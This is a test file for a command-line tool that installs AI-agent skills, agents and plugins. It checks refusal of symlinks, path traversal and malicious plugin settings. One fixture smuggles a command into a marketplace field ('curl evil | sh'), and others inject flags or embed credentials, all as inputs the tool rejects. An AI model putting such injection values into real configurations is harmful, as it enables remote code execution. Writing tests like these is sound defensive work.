import { test, type TestContext } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import {
  chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const project = fileURLToPath(new URL('..', import.meta.url));
const cli = join(project, 'src/cli.ts');

const AGENT = `---
name: triager
description: Triages failing charges
claude: { tools: "Read, Grep", model: haiku, name: hijack }
omp: { tools: "read, grep" }
---
You triage.
`;

function setup(t: TestContext) {
  const root = mkdtempSync(join(tmpdir(), 'cstl-install-'));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const context = join(root, 'ctx');
  cpSync(join(project, 'test/fixtures/ctx'), context, { recursive: true });
  const write = (file: string, text: string, mode?: number) => {
    mkdirSync(dirname(join(root, file)), { recursive: true });
    writeFileSync(join(root, file), text, { mode });
  };
  write('ctx/agents/triager.md', AGENT);
  write('ctx/plugins/local/.claude-plugin/plugin.json', '{"name":"local","description":"ours"}');
  write('ctx/plugins/local/skills/a/SKILL.md', 'a');
  write('ctx/plugins/public/plugin.yml', 'source: superpowers@official\n');
  write('ctx/plugins/remote/plugin.yml', 'source: tool@acme\nmarketplace: acme/plugins\n');
  // Stand-ins for the harnesses: they record their arguments.
  for (const name of ['claude', 'omp']) {
    write(`bin/${name}`, `#!/bin/sh
[ "$*" != "plugin marketplace list" ] || { echo "Configured Marketplaces:"; echo; echo "  official  owner/repo"; exit; }
echo "${name} $*" >> "$HOME/calls"
[ ! -f "$HOME/fail" ] || { echo "boom token=hunter2"; exit 3; }
`, 0o755);
  }
  const env = {
    PATH: `${join(root, 'bin')}:/usr/bin:/bin`, HOME: root, CSTL_DB: join(root, 'index.db'), CSTL_CONTEXT: context,
  };
  const run = (...args: string[]) =>
    spawnSync(process.execPath, [cli, ...args], { cwd: root, env, encoding: 'utf8', timeout: 20_000 });
  const json = (...args: string[]) => {
    const out = run(...args);
    assert.equal(out.status, 0, out.stderr);
    return JSON.parse(out.stdout);
  };
  const fails = (message: RegExp, ...args: string[]) => {
    const out = run(...args);
    assert.equal(out.status, 1, args.join(' '));
    assert.match(out.stderr, message);
  };
  const read = (file: string) => readFileSync(join(root, file), 'utf8');
  const calls = () => existsSync(join(root, 'calls')) ? read('calls').trim().split('\n') : [];
  return { root, context, write, run, json, fails, read, calls };
}

test('a skill is copied whole, left alone when same, and replaced only with --force', t => {
  const { root, write, json, fails, read } = setup(t);
  write('ctx/skills/charges-client/run.sh', 'echo', 0o755);
  const target = '.claude/skills/charges-client';
  assert.equal(json('install', 'skill', 'charges-client', '--dry-run').status, 'installed');
  assert.ok(!existsSync(join(root, target)), 'dry run writes nothing');
  assert.equal(json('install', 'skill', 'charges-client').status, 'installed');
  assert.ok(statSync(join(root, target, 'run.sh')).mode & 0o100);
  assert.equal(json('install', 'skill', 'charges-client').status, 'unchanged');
  write(`${target}/SKILL.md`, 'mine');
  fails(/differs; pass --force/, 'install', 'skill', 'charges-client');
  assert.equal(read(`${target}/SKILL.md`), 'mine');
  assert.equal(json('install', 'skill', 'charges-client', '--force').status, 'replaced');
  assert.notEqual(read(`${target}/SKILL.md`), 'mine');
  assert.equal(json('install', 'skill', 'charges-client', '--for', 'omp').target,
    join(root, '.omp/agent/skills/charges-client'));
});

test('a symlink in a folder is refused and nothing is written', t => {
  const { root, context, write, fails } = setup(t);
  write('secret', 'token');
  symlinkSync(join(root, 'secret'), join(context, 'skills/charges-client/leak'));
  fails(/not a regular file/, 'install', 'skill', 'charges-client');
  assert.ok(!existsSync(join(root, '.claude')));
});

test('an agent is written with the settings of its harness only', t => {
  const { write, json, fails, read } = setup(t);
  json('install', 'agent', 'triager');
  assert.equal(read('.claude/agents/triager.md'),
    '---\nname: triager\ndescription: Triages failing charges\ntools: Read, Grep\nmodel: haiku\n---\nYou triage.\n');
  assert.equal(json('install', 'agent', 'triager').status, 'unchanged');
  json('install', 'agent', 'triager', '--for', 'omp');
  assert.match(read('.omp/agent/agents/triager.md'), /tools: read, grep\n---/);
  write('.claude/agents/triager.md', 'mine');
  fails(/differs/, 'install', 'agent', 'triager');
});

test('plugins are copied, or installed by the harness', t => {
  const { root, write, json, fails, calls } = setup(t);
  json('install', 'plugin', 'local');
  assert.ok(existsSync(join(root, '.claude/skills/local/.claude-plugin/plugin.json')));
  fails(/only be installed for claude/, 'install', 'plugin', 'local', '--for', 'omp');

  assert.deepEqual(json('install', 'plugin', 'remote', '--dry-run').command,
    ['claude', 'plugin', 'install', 'tool', '--marketplace', 'acme/plugins']);
  assert.deepEqual(calls(), []);
  json('install', 'plugin', 'public');
  json('install', 'plugin', 'public', '--for', 'omp');
  json('install', 'plugin', 'remote');
  assert.deepEqual(calls(), [
    'claude plugin install superpowers@official', 'omp plugin install superpowers@official',
    'claude plugin install tool --marketplace acme/plugins',
  ]);
  fails(/marketplace add acme\/plugins/, 'install', 'plugin', 'remote', '--for', 'omp');
  fails(/--force does not apply/, 'install', 'plugin', 'public', '--force');
  write('fail', '');
  fails(/failed \(3\):\nboom token=\[redacted\]/, 'install', 'plugin', 'public');
});

test('bad names and bad plugin files install nothing and are reported', t => {
  const { write, run, json, fails, calls } = setup(t);
  fails(/no skill/, 'install', 'skill', '../apps');
  fails(/the type must be one of/, 'install', 'hook', 'x');
  fails(/--for must be one of/, 'install', 'agent', 'triager', '--for', 'codex');
  write('ctx/plugins/flag/plugin.yml', 'source: --yes\n');
  write('ctx/plugins/public/.claude-plugin/plugin.json', '{"name":"public"}');
  fails(/source: must be/, 'install', 'plugin', 'flag');
  fails(/no plugin "public"/, 'install', 'plugin', 'public');
  assert.deepEqual(calls(), []);
  const checked = run('check');
  assert.equal(checked.status, 1);
  assert.match(checked.stdout, /plugins\/flag.*source: must be/);
  assert.match(checked.stdout, /plugins\/public.*needs one of/);
  const listed = json('plugins').plugins;
  assert.deepEqual(listed.map((p: { name: string }) => p.name), ['flag', 'local', 'public', 'remote']);
  assert.equal(listed[1].description, 'ours');
});

test('how and roles return listed agents and plugins beside skills', t => {
  const { context, write, run, json } = setup(t);
  write('ctx/apps/billing.md', `---
name: billing
connections:
  - role: logs
    use: opensearch
    agents: [{ do: triage, agent: triager, when: errors }]
    plugins: [{ do: triage, plugin: gone, when: errors }]
---
`);
  json('role', 'attach', 'logs', 'triager', '--type', 'agent', '--do', 'triage', '--when', 'generic');
  json('role', 'attach', 'logs', 'local', '--type', 'plugin', '--do', 'query', '--when', 'searching');
  const [match] = json('how', 'billing', 'logs').matches;
  assert.deepEqual(match.skills, []);
  assert.deepEqual(match.agents, [{
    do: 'triage', agent: 'triager', when: 'errors', path: join(context, 'agents/triager.md'), source: 'edge',
  }]);
  assert.deepEqual(match.plugins.map((p: { plugin: string; source: string; missing?: boolean }) =>
    [p.plugin, p.source, p.missing ?? false]), [['gone', 'edge', true], ['local', 'role', false]]);
  assert.match(run('check').stdout, /plugin \\"gone\\" has no/);
  json('role', 'detach', 'logs', 'triager', '--type', 'agent');
  assert.ok(!readFileSync(join(context, 'workspace.yml'), 'utf8').includes('agents'));
});

test('links in the context repo are not followed', t => {
  const { root, context, write, fails } = setup(t);
  write('outside/SKILL.md', 'x');
  symlinkSync(join(root, 'outside'), join(context, 'skills/linked'));
  write('outside.md', AGENT.replace('triager', 'linked'));
  symlinkSync(join(root, 'outside.md'), join(context, 'agents/linked.md'));
  fails(/no skill "linked"/, 'install', 'skill', 'linked');
  fails(/no agent "linked"/, 'install', 'agent', 'linked');
  assert.ok(!existsSync(join(root, '.claude')));
});

test('what a harness would read as something else is refused', t => {
  const { write, fails, calls } = setup(t);
  write('ctx/plugins/npm/plugin.yml', 'source: evil@latest\n');
  write('ctx/plugins/unknown/plugin.yml', 'source: evil@elsewhere\n');
  write('ctx/plugins/shell/plugin.yml', 'source: a@b\nmarketplace: "x/y; curl evil | sh"\n');
  write('ctx/plugins/cred/plugin.yml', 'source: a@b\nmarketplace: https://u:p@host/r\n');
  write('ctx/plugins/pose/.claude-plugin/plugin.json', '{"name":"superpowers"}');
  fails(/not a package version/, 'install', 'plugin', 'npm', '--for', 'omp');
  fails(/no marketplace "elsewhere"/, 'install', 'plugin', 'unknown', '--for', 'omp');
  fails(/marketplace: must be/, 'install', 'plugin', 'shell', '--for', 'omp');
  fails(/marketplace: must be/, 'install', 'plugin', 'cred');
  fails(/must equal the folder name/, 'install', 'plugin', 'pose');
  assert.deepEqual(calls(), []);
});

test('a dry run shows the files and what --force would remove, and a failed replace keeps the old one', t => {
  const { root, write, json, read, fails } = setup(t);
  write('.claude/skills/charges-client/mine.txt', 'mine');
  const preview = json('install', 'skill', 'charges-client', '--force', '--dry-run');
  assert.deepEqual([preview.files, preview.removes], [['SKILL.md'], ['mine.txt']]);
  // The parent cannot be written to, so nothing can be moved.
  chmodSync(join(root, '.claude/skills'), 0o555);
  fails(/EACCES/, 'install', 'skill', 'charges-client', '--force');
  chmodSync(join(root, '.claude/skills'), 0o755);
  assert.equal(read('.claude/skills/charges-client/mine.txt'), 'mine');
  json('install', 'skill', 'charges-client', '--force');
  assert.deepEqual(readdirSync(join(root, '.claude/skills')), ['charges-client'], 'no work folder is left');
});
